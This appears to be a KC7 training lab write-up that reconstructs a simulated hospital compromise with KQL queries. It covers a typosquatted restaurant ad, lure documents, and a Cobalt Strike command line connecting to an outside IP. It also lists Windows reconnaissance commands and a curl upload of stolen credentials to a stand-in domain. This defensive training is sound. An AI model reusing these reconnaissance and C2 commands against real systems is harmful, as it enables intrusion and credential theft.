# KC7: JoJo's Hospital Ransomware Investigation_sec-2

## Section 2: Initial Compromise, Credential Theft, and Network Reconnaissance

## 1\. Investigation Overview

Following the findings from Section 1, the investigation moved further back in the attack timeline to understand how the attackers initially gained access to JoJo's Hospital and how they obtained credentials associated with the hospital's internal systems.

The investigation began with information about a suspicious sponsored Google search advertisement for Raising Cane's, a restaurant located across the street from JoJo's Hospital and popular among hospital employees.

The advertisement appeared legitimate, but the investigation identified a suspicious domain:

`raisinkanes.com`

This domain was associated with a fake promotional campaign that potentially tricked hospital employees into visiting malicious websites and downloading suspicious files.

Using Kusto Query Language (KQL), I investigated outbound network connections, downloaded files, file creation events, and process execution activity across affected workstations.

The investigation revealed the following attack progression:

1. Hospital employees generated outbound requests to a suspicious Raising Cane's lookalike domain.
2. The suspicious advertisement activity was associated with additional malicious domains.
3. Employees were exposed to fraudulent promotional documents, including DOCX and PDF files.
4. A workstation named `RQJQ-MACHINE` was identified as the first observed host associated with the malicious promotion document.
5. The attackers deployed `cobaltstrike.exe` and established a connection to external infrastructure.
6. They performed system and network discovery using native Windows commands.
7. The attackers subsequently accessed Anthony Davis's workstation, `AMFB-MACHINE`.
8. They used Advanced IP Scanner to investigate the hospital network.
9. Network diagrams and a credentials file were collected, compressed into an archive, and transferred to attacker-controlled infrastructure.

The objective of this section was to reconstruct the activities preceding the ransomware deployment and identify how sensitive information could have been exposed.

---

## 2\. Investigating the Fake Raising Cane's Advertisement

### 2.1 Background and initial suspicion

A few weeks before the ransomware incident, an employee reported seeing a sponsored Google search result advertising Raising Cane's.

The restaurant had a location across the street from JoJo's Hospital and was popular among hospital employees, making the advertisement particularly believable.

However, the domain identified during the investigation was:

`raisinkanes.com`

This was a suspicious lookalike domain resembling the legitimate Raising Cane's brand.

The similarity between the domain name and the restaurant's name suggested a possible typosquatting or brand-impersonation campaign.

Typosquatting involves registering domains that closely resemble legitimate websites, often to trick users into visiting malicious destinations.

In this case, the suspicious advertisement may have been used to attract employees through a familiar restaurant promotion.

### 2.2 Counting outbound requests to the suspicious domain

I started by examining outbound network events to determine how frequently hospital systems communicated with the suspicious domain.

**KQL Query 1**

```kql
OutboundNetworkEvents
| where url contains "raisinkanes.com"
| count
```

**Explanation:**

This query contains two operations:

- `OutboundNetworkEvents` selects records containing outbound network activity.
- `where url contains "raisinkanes.com"` filters the records to include URLs containing the suspicious domain.
- `count` calculates the number of matching records.

The `contains` operator performs a substring search within the URL field. This means the query can match the specified text wherever it appears in the URL.

Unlike an exact equality comparison, `contains` is useful when the complete URL is unknown or when investigating a domain that may appear alongside additional URL paths or parameters.

**Finding:**

The query returned **26 outbound web requests** containing `raisinkanes.com`.

This established that hospital systems had communicated with the suspicious domain multiple times.

The number of requests suggested that the activity was not limited to a single network event.

### 2.3 Identifying the number of unique source IP addresses

After establishing the total number of outbound requests, I wanted to determine how many different source IP addresses were involved.

This was important because multiple requests could originate from the same computer or user.

**KQL Query 2**

```kql
OutboundNetworkEvents
| where url contains "raisinkanes.com"
| distinct src_ip
| count
```

**Explanation:**

The query performs three operations:

1. `where url contains "raisinkanes.com"` filters outbound events associated with the suspicious domain.
2. `distinct src_ip` removes duplicate source IP addresses.
3. `count` counts the remaining unique IP addresses.

The `distinct` operator is particularly useful here because it prevents repeated connections from the same source IP from being counted as separate systems.

For example, if one computer generated five requests to the domain, its IP address would still appear only once after applying `distinct`.

**Finding:**

The query returned **24 unique source IP addresses**.

| Indicator | Result |
| --- | --: |
| Total outbound requests | 26 |
| Unique source IP addresses | 24 |

This showed that the suspicious domain was contacted from multiple source IP addresses.

The difference between the total requests and unique IP addresses indicated that some source IP addresses generated more than one request.

However, unique IP addresses do not necessarily represent unique employees or physical computers because shared network addresses, NAT, and dynamic addressing can affect the relationship between IP addresses and individual users.

Nevertheless, the result provided a useful indication of the potential reach of the suspicious advertisement campaign.

---

## 3\. Identifying Additional Suspicious Domains

After identifying the fake Raising Cane's domain, I continued investigating outbound network activity to determine whether employees were redirected or exposed to additional suspicious websites.

The objective was to identify other domains associated with the campaign.

### 3.1 Identifying the first additional suspicious domain

**KQL Query 3**

```kql
OutboundNetworkEvents
| where url contains "nothing"
```

**Explanation:**

- `OutboundNetworkEvents` selects outbound network records.
- `where` filters the records.
- `url contains "nothing"` searches for the substring `nothing` within the URL field.

I used a substring search because I did not initially know the complete domain name.

**Finding:**

The investigation identified the following suspicious domain:

`nothing-to-see-here.net`

This domain was associated with the suspicious website activity following the fake advertisement campaign.

The discovery provided another indicator for investigating the attacker's infrastructure and subsequent file transfers.

### 3.2 Identifying another suspicious domain

I continued searching for additional outbound connections using another distinctive term.

**KQL Query 4**

```kql
OutboundNetworkEvents
| where url contains "totally"
```

**Explanation:**

- `OutboundNetworkEvents` selects outbound network activity.
- `where url contains "totally"` filters URLs containing the specified substring.

The objective was to identify additional domains that may have been involved in the suspicious browsing and redirection activity.

**Finding:**

The query identified another domain:

`totally-legit-domain.com`

This domain represented an additional suspicious indicator associated with the activity under investigation.

At this stage, the investigation had identified three domains of interest:

| Domain | Investigation significance |
| --- | --- |
| `raisinkanes.com` | Fake Raising Cane's lookalike domain |
| `nothing-to-see-here.net` | Suspicious website and later data-exfiltration destination |
| `totally-legit-domain.com` | Additional suspicious domain identified through outbound network activity |

The presence of multiple suspicious domains suggested that the campaign involved more than one external website.

The exact infrastructure relationship between these domains would require additional DNS or network evidence.

---

## 4\. Investigating Suspicious Downloads

After identifying the suspicious domains, I wanted to determine what happened when employees interacted with the websites.

The next step was to examine outbound network events associated with document downloads.

The investigation identified two suspicious promotional files:

- `Raisin_Kane_Promo_Offer.docx`
- `Raisin_Kane_Free_Meal_Voucher.pdf`

These filenames were designed to resemble legitimate restaurant promotions.

Using promotional documents as lures is a common social engineering technique because users may be more willing to open a document that appears relevant to an offer or reward.

### 4.1 Searching for DOCX downloads

**KQL Query 5**

```kql
OutboundNetworkEvents
| where url contains "docx"
```

**Explanation:**

- `OutboundNetworkEvents` selects outbound network activity.
- `where url contains "docx"` searches for URLs containing the substring `docx`.

This helped identify network requests associated with Microsoft Word documents.

**Finding:**

The investigation identified a suspicious document named:

`Raisin_Kane_Promo_Offer.docx`

The document appeared to be part of the fake promotional campaign.

Its filename suggested that it was intended to convince employees to open what looked like a restaurant promotion.

### 4.2 Searching for PDF downloads

I also searched for suspicious PDF documents associated with the same campaign.

**KQL Query 6**

```kql
OutboundNetworkEvents
| where url contains "pdf"
```

**Explanation:**

- `OutboundNetworkEvents` selects outbound network records.
- `where url contains "pdf"` searches URLs for the substring `pdf`.

This allowed me to identify network requests associated with PDF documents.

**Finding:**

The investigation identified another suspicious file:

`Raisin_Kane_Free_Meal_Voucher.pdf`

The attackers appeared to use multiple promotional document formats to make the campaign more convincing.

| Filename | File type | Apparent purpose |
| --- | --- | --- |
| `Raisin_Kane_Promo_Offer.docx` | Microsoft Word document | Fake promotional offer |
| `Raisin_Kane_Free_Meal_Voucher.pdf` | PDF document | Fake free-meal voucher |

These files were important indicators because they provided a possible connection between the suspicious advertisement campaign and the later malware activity.

It is important to note that searching outbound URLs for file extensions identifies matching network requests. The later file creation and process execution events provide additional evidence about files appearing on individual computers and being opened.

---

## 5\. Identifying the First Observed Affected Workstation

After discovering the suspicious promotional documents, I moved to the `FileCreationEvents` table.

The objective was to determine which computers had files associated with the fake Raising Cane's campaign and identify the earliest observed affected workstation.

### 5.1 Searching for suspicious promotional files

**KQL Query 7**

```kql
FileCreationEvents
| where filename contains "raisin_kane"
```

**Explanation:**

- `FileCreationEvents` selects file creation activity.
- `where` applies a filter to the file records.
- `filename contains "raisin_kane"` searches for filenames containing the specified substring.

The `contains` operator is useful here because it identifies matching filenames without requiring an exact filename.

This allowed me to search for files associated with the Raising Cane's-themed campaign, including promotional documents with different extensions.

**Finding:**

The investigation identified a workstation named:

`RQJQ-MACHINE`

This was the first observed host associated with the suspicious promotional file in the investigation notes.

The following details were recorded:

| Attribute | Value |
| --- | --- |
| Hostname | `RQJQ-MACHINE` |
| Timestamp | `2024-05-01 09:56:50 UTC` |
| SHA256 | `bd886046266b909a8ca5f19f16e5606baf73194a70632c81fdc44ef39ba29712` |

The SHA256 hash provides a unique cryptographic fingerprint for the identified file.

It can be used to correlate the same file across endpoint records, forensic evidence, and threat intelligence sources.

The timestamp established an important reference point for reconstructing the initial compromise timeline.

### 5.2 Investigating all files created on the affected workstation

After identifying `RQJQ-MACHINE`, I expanded the investigation to inspect other files created on that workstation.

**KQL Query 8**

```kql
FileCreationEvents
| where hostname == "RQJQ-MACHINE"
```

**Explanation:**

- `FileCreationEvents` selects file creation records.
- `where hostname == "RQJQ-MACHINE"` filters the events to include only files associated with the identified workstation.

Unlike the previous query, which searched for filenames containing `raisin_kane`, this query retrieves file creation events from the entire workstation.

This is useful when investigating a compromised endpoint because malicious activity may involve files that do not share the same naming pattern as the initial phishing document.

**Finding:**

While examining the file creation records, I identified another suspicious executable:

`cobaltstrike.exe`

The investigation notes indicated that this executable was dropped shortly after the suspicious DOCX document appeared on the workstation.

This was a significant discovery because it connected the promotional document campaign to the deployment of a tool associated with remote access and post-exploitation activity.

The appearance of `cobaltstrike.exe` suggested that the attackers were attempting to establish a foothold beyond simply delivering a malicious document.

---

## 6\. Investigating Process Execution on RQJQ-MACHINE

After identifying the suspicious files, I moved to the `ProcessEvents` table to determine what actually happened when the promotional document was opened.

File creation events establish that files appeared on a computer, but process execution events provide information about how applications and executables were launched.

### 6.1 Filtering process events around the initial infection

**KQL Query 9**

```kql
ProcessEvents
|where hostname == "RQJQ-MACHINE"
| where timestamp between (datetime(2024-05-01) .. datetime(2024-05-02))
```

**Explanation:**

This query filters process execution events using the affected hostname and a specified date range.

The first condition:

```kql
|where hostname == "RQJQ-MACHINE"
```

Restricts the records to process activity on the identified workstation.

The second condition:

```kql
| where timestamp between (datetime(2024-05-01) .. datetime(2024-05-02))
```

Filters the records according to their timestamps.

- `timestamp` represents the event time.
- `between` selects values within the specified range.
- `datetime()` defines the date boundaries.

This allowed me to examine process activity around May 1, when the suspicious promotional document was first observed.

### 6.2 Identifying the user who opened the promotional document

While examining the `process_commandline` field, I identified an execution event involving Microsoft Word.

The command line was:

```cmd
"C:\Program Files\Microsoft Office\Office16\WINWORD.EXE" "C:\Users\evbrowne\Downloads\Raisin_Kane_Promo_Offer.docx"
```

#### Understanding the command

The command contains two important components.

**1\. Microsoft Word executable**

```text
C:\Program Files\Microsoft Office\Office16\WINWORD.EXE
```

This is the executable used to launch Microsoft Word.

`WINWORD.EXE` is the Microsoft Word application process.

**2\. Document argument**

```text
C:\Users\evbrowne\Downloads\Raisin_Kane_Promo_Offer.docx
```

This is the document supplied to Microsoft Word.

When the command executes, Microsoft Word opens the specified DOCX file.

**Finding:**

The document was opened from the Downloads directory of the following Windows user:

`evbrowne`

This identified the user account associated with the first observed workstation activity involving the promotional document.

The execution event was important because it moved the investigation beyond simply identifying a suspicious downloaded file. It showed that the document was actually opened through Microsoft Word.

However, the process command line alone does not establish exactly which document feature triggered the subsequent malware activity. Confirming whether exploitation, embedded content, or another execution mechanism was involved would require further document or endpoint forensic evidence.

### 6.3 Identifying the Cobalt Strike connection

After examining the document execution, I continued reviewing process activity and found evidence that the attackers used Cobalt Strike to communicate with an external IP address.

The suspicious command line was:

```cmd
"C:\ProgramData\cobaltstrike.exe" --connect 93.238.22.122:50050
```

The connection details were:

| Attribute | Value |
| --- | --- |
| Executable | `cobaltstrike.exe` |
| Executable location | `C:\ProgramData\cobaltstrike.exe` |
| Destination IP | `93.238.22.122` |
| Destination port | `50050` |

#### Understanding the command

**1\. Executable path**

```text
C:\ProgramData\cobaltstrike.exe
```

This identifies the location of the executable being launched.

**2\.** `--connect`

This argument specifies the connection destination for the executable.

**3\. Destination address and port**

```text
93.238.22.122:50050
```

This identifies the external IP address and port used by the process.

The command indicated that the executable attempted to establish a connection to the specified external endpoint.

### Investigation significance

Cobalt Strike is a commercial adversary simulation framework used by security professionals for authorized red-team operations.

However, its capabilities are also abused by threat actors for post-exploitation activities, command execution, and remote control of compromised systems.

In this investigation, the use of an executable named `cobaltstrike.exe`, its appearance immediately after suspicious promotional document activity, and its connection to external infrastructure made it a significant malicious indicator.

This suggested that the attackers had moved beyond the initial phishing stage and were attempting to establish or maintain remote access to the compromised workstation.

---

## 7\. Investigating Attacker Discovery Activity

After identifying the suspicious Cobalt Strike activity, I continued investigating the attacker's actions on `RQJQ-MACHINE`.

The objective was to understand what the attackers did after establishing access to the workstation.

The next set of process records revealed commands commonly associated with system and network reconnaissance.

### 7.1 Filtering process activity during the discovery period

**KQL Query 10**

```kql
ProcessEvents
| where hostname == "RQJQ-MACHINE"
| where timestamp between (datetime(2024-05-02) .. datetime(2024-05-04))
```

**Explanation:**

This query applies two conditions:

- `where hostname == "RQJQ-MACHINE"` limits the investigation to the initially identified workstation.
- `where timestamp between (...)` selects process events from the specified date range.

The purpose was to examine activity following the initial infection and identify commands executed by the attackers.

### 7.2 Identifying the system discovery commands

By examining the `process_commandline` records returned by the query, I identified several commands executed by the attackers.

The first command identified was:

```cmd
systeminfo
```

This was followed by five additional commands:

```cmd
ipconfig /all
netstat -an
net user
net localgroup administrators
net view
```

These commands are native Windows utilities that can be used to gather information about a compromised computer and its surrounding network environment.

### 7.3 Understanding the discovery commands

#### 1\. `systeminfo`

```cmd
systeminfo
```

This command displays detailed information about the Windows operating system and computer.

Depending on the system, the output can include:

- Operating system name and version.
- OS build information.
- System manufacturer and model.
- Installed updates.
- System boot time.
- Domain membership.
- Available memory and system configuration.

**Investigation significance:**

The attackers could use this information to understand the compromised computer's operating environment and identify useful characteristics before performing further actions.

#### 2\. `ipconfig /all`

```cmd
ipconfig /all
```

`ipconfig` is a Windows utility used to display and manage network interface configuration.

The `/all` option displays detailed configuration information for available network adapters.

The output can include:

- IP addresses.
- Subnet masks.
- Default gateways.
- MAC addresses.
- DNS servers.
- DHCP configuration.
- Network adapter information.

**Investigation significance:**

This information helps identify the workstation's network configuration and provides insight into the internal network environment.

It can also reveal network addressing and DNS infrastructure that may be useful during subsequent reconnaissance.

#### 3\. `netstat -an`

```cmd
netstat -an
```

`netstat` displays network connection information.

The two arguments are:

- `-a`: Displays active connections and listening ports.
- `-n`: Displays addresses and port numbers in numerical format instead of resolving names.

**Investigation significance:**

The attackers could use this information to examine current network connections and identify services listening on the compromised workstation.

This can help them understand what network activity is occurring and which ports or services may be available.

#### 4\. `net user`

```cmd
net user
```

This command displays information about user accounts on a Windows system.

When executed without specifying a particular account, it generally lists available local user accounts.

**Investigation significance:**

The attackers could use the command to identify accounts present on the compromised computer.

This information may help them determine which accounts could be relevant to further access or privilege investigation.

#### 5\. `net localgroup administrators`

```cmd
net localgroup administrators
```

This command displays the members of the local Administrators group.

The Administrators group contains accounts with administrative privileges on the computer.

**Investigation significance:**

Identifying administrator accounts helps attackers understand the available privilege structure and determine which users may have elevated access.

It also provides valuable information for defenders investigating possible privilege abuse.

#### 6\. `net view`

```cmd
net view
```

This command displays computers or shared resources visible through Windows network browsing.

Its output can provide information about systems and network resources available in the environment.

**Investigation significance:**

The attackers could use this command to identify other computers and shared resources accessible through the network.

This is relevant because the subsequent investigation identified activity involving hospital network diagrams and shared information.

### 7.4 Analysis of the discovery activity

The sequence of commands demonstrated deliberate system and network reconnaissance.

Rather than immediately encrypting files or disrupting the workstation, the attackers first collected information about:

- The operating system and computer configuration.
- Network adapters and IP addressing.
- Existing network connections.
- Available user accounts.
- Administrative privileges.
- Other visible computers and network resources.

These commands are legitimate Windows administrative utilities and are not malicious by themselves.

However, their execution in the context of a compromised workstation, following suspicious document activity and Cobalt Strike deployment, strongly suggested that they were being used for attacker reconnaissance.

This activity is consistent with the MITRE ATT&CK tactic of Discovery.

---

## 8\. Investigating Access to Anthony Davis's Workstation

After identifying the initial compromise on `RQJQ-MACHINE`, I wanted to determine whether the attackers had expanded their access to other systems within the hospital.

Section 1 had already identified Anthony Davis's workstation as an important endpoint because it contained the ransom note associated with the ransomware incident.

I therefore shifted the investigation toward `AMFB-MACHINE`.

### 8.1 Identifying Anthony Davis's workstation

I first queried the employee database to identify the employee associated with the hostname.

**KQL Query 11**

```kql
Employees
| where hostname contains "AMFB-MACHINE"
```

**Explanation:**

- `Employees` selects the employee information table.
- `where` filters the records.
- `hostname contains "AMFB-MACHINE"` searches for hostnames containing the specified text.

The use of `contains` allows substring matching rather than requiring the complete hostname to match exactly.

**Investigation significance:**

This allowed me to identify the employee information associated with the workstation that had already been investigated in Section 1.

The machine was associated with Anthony Davis, a Senior IT Administrator.

This workstation became an important target for further investigation because it was later linked to suspicious Cobalt Strike activity.

### 8.2 Searching for Cobalt Strike activity on Anthony's workstation

After identifying the workstation, I searched the process event records for activity involving Cobalt Strike.

**KQL Query 12**

```kql
ProcessEvents
| where hostname contains "AMFB-MACHINE"
|where process_commandline contains "cobalt"
```

**Explanation:**

This query uses two filters:

**First filter:**

```kql
where hostname contains "AMFB-MACHINE"
```

This restricts the results to process events associated with Anthony Davis's workstation.

**Second filter:**

```kql
where process_commandline contains "cobalt"
```

This searches the process command-line field for the substring `cobalt`.

The query can therefore identify command lines containing references to Cobalt Strike, including executable names or related arguments.

The important point is that both conditions must match for an event to appear in the result.

**Finding:**

The investigation identified Cobalt Strike activity on Anthony Davis's workstation.

The attackers used the same external IP address and executable identified during the initial compromise investigation.

The connection occurred at:

`2024-05-14 12:24:45 UTC`

The identified destination was:

`93.238.22.122`

The executable was:

`cobaltstrike.exe`

This was a significant discovery because it connected the suspicious activity on the initial workstation to Anthony Davis's computer.

It suggested that the attackers had gained access to another important workstation within the hospital environment.

The use of the same external IP address and executable provided a strong correlation between the two endpoint investigations.

---

## 9\. Investigating Network Reconnaissance on Anthony Davis's Workstation

After identifying Cobalt Strike activity on `AMFB-MACHINE`, I investigated the additional commands and tools used by the attackers.

The objective was to determine whether they had begun mapping the hospital's internal network and collecting sensitive network information.

### 9.1 Filtering process events during the investigation period

**KQL Query 13**

```kql
ProcessEvents
| where hostname == "AMFB-MACHINE"
| where timestamp between (datetime(2024-05-13) .. datetime(2024-05-17))
```

**Explanation:**

This query filters process execution records according to the affected hostname and investigation period.

First:

```kql
where hostname == "AMFB-MACHINE"
```

This selects process events associated with Anthony Davis's workstation.

Second:

```kql
where timestamp between (datetime(2024-05-13) .. datetime(2024-05-17))
```

This filters the process events to the specified date range.

The query was used to examine activity surrounding the observed Cobalt Strike connection on May 14.

By reviewing the `process_commandline` field, I identified a network scanning tool and evidence of sensitive file collection.

### 9.2 Identifying the network scanning tool

The investigation revealed that the attackers used an executable named:

`advanced-ip-scanner.exe`

Advanced IP Scanner is a network discovery utility that can be used to identify systems and devices on a network.

It can help identify:

- Active IP addresses.
- Devices responding to network discovery.
- Hostnames.
- Network device information.
- Available shared resources and services, depending on the accessible environment.

Although the tool can be used legitimately by network administrators, its use on a compromised workstation was suspicious in this context.

The attackers had already established Cobalt Strike activity on Anthony Davis's workstation and had previously executed several native Windows discovery commands.

The introduction of a dedicated network scanning utility indicated a more focused effort to understand the hospital's internal network.

### Investigation significance

The use of Advanced IP Scanner represented a progression from basic host discovery to more targeted network reconnaissance.

The attackers were no longer investigating only the compromised workstation. They were attempting to understand the wider environment and identify systems and information that could support further activity.

---

## 10\. Identifying the Collection of Sensitive Network Information

While examining the process activity associated with Anthony Davis's workstation, I identified evidence that the attackers had collected sensitive files from the hospital environment.

Two important files were identified:

1. `network_diagrams.pdf`
2. `credentials.txt`

### 10.1 Network diagrams

The file:

`network_diagrams.pdf`

contained diagrams describing the hospital's network layout.

Network diagrams are valuable to attackers because they can provide an overview of the organization's infrastructure.

Depending on the information contained in the diagrams, they may reveal:

- Network architecture.
- Relationships between internal systems.
- Network segments.
- Server locations.
- Connectivity between departments.
- Important infrastructure components.

Possession of these diagrams could make further reconnaissance and lateral movement easier because attackers would have additional information about how the environment was structured.

### 10.2 Credentials file

The second file identified was:

`credentials.txt`

This file contained usernames and passwords.

This was one of the most important findings in the investigation.

Credential files may expose access information for multiple systems, depending on how an organization stores and manages its internal credentials.

If valid passwords are stored in readable files, an attacker who obtains those files may be able to access other systems using the exposed accounts.

The presence of this file on the compromised workstation therefore represented a significant security concern.

It also provided a plausible connection to the earlier investigation context, which indicated that credentials associated with the hospital had been obtained and later purchased by another hacking group.

However, the actual contents of `credentials.txt` were not included in the supplied investigation notes. Therefore, I cannot confirm which specific accounts or passwords were contained in the file or whether Anthony Davis's exact credentials were among them.

---

## 11\. Compressing and Exfiltrating the Collected Information

After collecting the network diagrams and credentials file, the attackers compressed the information into a ZIP archive.

The identified archive was:

`important_network_info.zip`

The archive contained the files collected during the reconnaissance stage:

- `network_diagrams.pdf`
- `credentials.txt`

### 11.1 Understanding the purpose of compression

ZIP compression allows multiple files to be packaged into a single archive.

This offers several advantages during data collection and transfer:

- Multiple files can be grouped together.
- The resulting archive may be smaller than the original collection.
- File organization becomes easier.
- Transferring one archive can be more convenient than transferring multiple separate files.

In this incident, the archive grouped sensitive network information and credentials into a single package.

Compression alone does not prove an attempt to evade security monitoring, but creating a single archive before external transfer is a common data-staging technique.

### 11.2 Identifying the exfiltration destination

The attackers used `curl` to upload the compressed archive to an external domain.

The destination was:

`nothing-to-see-here.net`

This was particularly important because the same domain had already appeared earlier in the outbound network investigation.

The connection established another relationship between the suspicious website infrastructure and the activity performed on Anthony Davis's workstation.

### 11.3 Understanding curl

`curl` is a command-line utility used to transfer data through network protocols such as HTTP and HTTPS.

It can be used to:

- Retrieve files from remote servers.
- Submit HTTP requests.
- Upload files.
- Communicate with web services.
- Transfer information between local and remote systems.

In this investigation, the attackers used `curl` to transfer `important_network_info.zip` to `nothing-to-see-here.net`.

The exact command-line arguments, destination URL path, and upload timestamp were not included in the supplied notes, so I have not reconstructed or invented them.

### Investigation significance

This activity established that the attackers had collected sensitive internal network information and prepared it for external transfer.

The stolen material included both network architecture information and credentials.

This was especially concerning because credentials could potentially provide access to additional hospital systems, while the network diagrams could help the attackers identify valuable internal infrastructure.

The identified external destination also matched a suspicious domain discovered earlier in the advertisement and outbound network investigation.

This provided an additional connection between the initial phishing campaign and the later information theft.

---

## 12\. Consolidated Indicators and Evidence

The following tables summarize the major indicators identified during Section 2.

### 12.1 Suspicious domains

| Indicator | Value | Investigation significance |
| --- | --- | --- |
| Fake advertisement domain | `raisinkanes.com` | Lookalike Raising Cane's domain |
| Suspicious domain | `nothing-to-see-here.net` | Associated with malicious activity and later archive upload |
| Suspicious domain | `totally-legit-domain.com` | Additional domain identified through outbound traffic |

### 12.2 Initial workstation information

| Attribute | Value |
| --- | --- |
| Hostname | `RQJQ-MACHINE` |
| Username | `evbrowne` |
| First observed file timestamp | `2024-05-01 09:56:50 UTC` |
| SHA256 | `bd886046266b909a8ca5f19f16e5606baf73194a70632c81fdc44ef39ba29712` |
| Initial suspicious document | `Raisin_Kane_Promo_Offer.docx` |
| Additional suspicious executable | `cobaltstrike.exe` |

### 12.3 Command-and-control indicators

| Attribute | Value |
| --- | --- |
| Executable | `cobaltstrike.exe` |
| Executable location | `C:\ProgramData\cobaltstrike.exe` |
| Destination IP | `93.238.22.122` |
| Destination port | `50050` |
| First identified endpoint | `RQJQ-MACHINE` |
| Additional affected endpoint | `AMFB-MACHINE` |
| Observed connection on Anthony's workstation | `2024-05-14 12:24:45 UTC` |

### 12.4 Reconnaissance tools and commands

| Indicator | Purpose |
| --- | --- |
| `systeminfo` | Operating system and computer information gathering |
| `ipconfig /all` | Network configuration discovery |
| `netstat -an` | Network connection and listening port discovery |
| `net user` | User account enumeration |
| `net localgroup administrators` | Local administrator group enumeration |
| `net view` | Network computer and shared resource discovery |
| `advanced-ip-scanner.exe` | Network host and device discovery |

### 12.5 Collected sensitive files

| Filename | Purpose or information |
| --- | --- |
| `network_diagrams.pdf` | Internal hospital network architecture information |
| `credentials.txt` | Usernames and passwords |
| `important_network_info.zip` | Archive containing the collected files |

### 12.6 Exfiltration information

| Attribute | Value |
| --- | --- |
| Transfer utility | `curl` |
| Archive | `important_network_info.zip` |
| Destination domain | `nothing-to-see-here.net` |
| Destination path | Not recorded in supplied notes |

---

## 13\. Investigation Timeline

The following timeline reconstructs the main events identified in the investigation.

| Date and time (UTC) | Host or infrastructure | Observed activity |
| --- | --- | --- |
| May 1, 2024, 09:56:50 | `RQJQ-MACHINE` | First observed suspicious promotional file event, associated SHA256 recorded. |
| May 1, 2024 | `RQJQ-MACHINE` | `Raisin_Kane_Promo_Offer.docx` opened through Microsoft Word. |
| May 1, 2024 | `RQJQ-MACHINE` | `cobaltstrike.exe` identified among subsequently created files. |
| May 1, 2024 | `RQJQ-MACHINE` | Cobalt Strike process connected to `93.238.22.122:50050`. |
| May 2-4, 2024 | `RQJQ-MACHINE` | Discovery commands executed to collect system, account, and network information. |
| May 13-17, 2024 | `AMFB-MACHINE` | Process activity investigated, including network scanning and collection of sensitive information. |
| May 14, 2024, 12:24:45 | `AMFB-MACHINE` | Cobalt Strike connection to `93.238.22.122` identified. |
| May 13-17, 2024 | `AMFB-MACHINE` | Advanced IP Scanner activity and collection of network diagrams and credentials identified. |
| May 13-17, 2024 | `AMFB-MACHINE` | Sensitive files staged into `important_network_info.zip` and transferred using `curl` to `nothing-to-see-here.net`. |

The exact timestamps for several process and file-transfer activities were not included in the supplied notes. Therefore, the timeline uses the available investigation windows rather than assigning unsupported timestamps.

---

## 14\. Attack Chain Analysis

Based on the collected evidence, the following sequence provides the most reasonable reconstruction of the activity identified in Section 2.

### Stage 1: Initial phishing and malvertising activity

Hospital employees were exposed to a suspicious sponsored advertisement impersonating Raising Cane's.

The associated lookalike domain was `raisinkanes.com`.

The advertisement appeared legitimate and may have encouraged employees to visit the malicious website.

The investigation identified 26 outbound requests associated with the domain from 24 unique source IP addresses.

### Stage 2: Malicious websites and document delivery

The investigation identified additional suspicious domains:

- `nothing-to-see-here.net`
- `totally-legit-domain.com`

It also identified two promotional documents:

- `Raisin_Kane_Promo_Offer.docx`
- `Raisin_Kane_Free_Meal_Voucher.pdf`

These documents appeared to be part of the social engineering campaign.

### Stage 3: Initial endpoint compromise

File creation and process execution records identified `RQJQ-MACHINE` as the first observed workstation associated with the suspicious promotional activity.

The document was opened through Microsoft Word under the account `evbrowne`.

Shortly afterward, `cobaltstrike.exe` appeared on the workstation.

### Stage 4: Establishing remote access

The Cobalt Strike executable connected to:

`93.238.22.122:50050`

This provided evidence of communication between the compromised endpoint and external infrastructure associated with the suspicious executable.

### Stage 5: System and network discovery

The attackers executed native Windows commands to gather information about the operating system, users, network configuration, active connections, administrative privileges, and visible network resources.

This activity indicated deliberate reconnaissance following the initial compromise.

### Stage 6: Access to Anthony Davis's workstation

Further investigation identified the same Cobalt Strike executable and external destination IP on `AMFB-MACHINE`.

The observed connection occurred on May 14, 2024, at 12:24:45 UTC.

This connected the initial Cobalt Strike activity to Anthony Davis's workstation.

### Stage 7: Network reconnaissance and sensitive data collection

The attackers used `advanced-ip-scanner.exe` to investigate the internal network.

They also collected:

- `network_diagrams.pdf`
- `credentials.txt`

These files contained information valuable for understanding the hospital's infrastructure and accessing its systems.

### Stage 8: Data staging and exfiltration

The collected files were compressed into:

`important_network_info.zip`

The attackers then used `curl` to transfer the archive to:

`nothing-to-see-here.net`

This represented the external transfer of sensitive hospital information.

---

## 15\. Final Assessment and Conclusion

The Section 2 investigation revealed evidence of an earlier compromise that preceded the ransomware deployment examined in Section 1.

The available records indicate that the attackers used a fake Raising Cane's promotional campaign to expose hospital employees to suspicious websites and documents.

The investigation identified 26 outbound requests to the lookalike domain `raisinkanes.com`, originating from 24 unique source IP addresses.

Subsequent analysis identified suspicious promotional documents, including a DOCX file and a PDF voucher. The first observed workstation associated with the promotional document activity was `RQJQ-MACHINE`, where the document was opened through Microsoft Word.

Following this activity, the attackers deployed `cobaltstrike.exe` and established communication with `93.238.22.122` on port `50050`.

They then performed system and network discovery using native Windows commands.

Further investigation revealed Cobalt Strike activity on Anthony Davis's workstation, `AMFB-MACHINE`, using the same external IP address and executable.

Once on this workstation, the attackers used Advanced IP Scanner to investigate the hospital network. They collected network diagrams and a credentials file, compressed the information into `important_network_info.zip`, and transferred it to `nothing-to-see-here.net` using `curl`.

### Key findings

1. **Initial access activity:** A suspicious Raising Cane's lookalike domain was associated with 26 outbound requests from 24 unique source IP addresses.
2. **Social engineering:** Fake promotional DOCX and PDF documents were identified.
3. **Initial affected workstation:** `RQJQ-MACHINE` was associated with the first observed promotional document activity.
4. **Malware deployment:** `cobaltstrike.exe` was identified shortly after the promotional document appeared.
5. **External communication:** The executable communicated with `93.238.22.122` on port `50050`.
6. **System discovery:** The attackers executed six Windows commands to enumerate system configuration, users, network connections, administrative privileges, and visible network resources.
7. **Additional workstation access:** The same Cobalt Strike infrastructure was identified on Anthony Davis's workstation.
8. **Network reconnaissance:** The attackers used `advanced-ip-scanner.exe` to investigate the hospital network.
9. **Credential exposure:** A file named `credentials.txt`, containing usernames and passwords, was collected.
10. **Sensitive information theft:** Network diagrams and credentials were compressed into `important_network_info.zip`.
11. **Data exfiltration:** The archive was transferred to `nothing-to-see-here.net`.

### Relationship to the credential compromise

One of the most important discoveries in this section was the collection and external transfer of `credentials.txt`.

The scenario indicates that credentials associated with the hospital were later obtained by another hacking group through the dark web.

The theft of a file containing usernames and passwords provides a plausible explanation for how credentials could have become available to other threat actors.

However, the supplied telemetry does not establish the exact contents of the stolen credential file, prove that Anthony Davis's specific password was included, or directly document the subsequent dark web transaction.

The findings therefore establish a potential credential exposure pathway rather than conclusively proving the exact credential-sale process.

### Overall incident assessment

The evidence demonstrates that the ransomware incident was preceded by a broader compromise involving social engineering, malicious document delivery, remote access, network reconnaissance, and the theft of sensitive internal information.

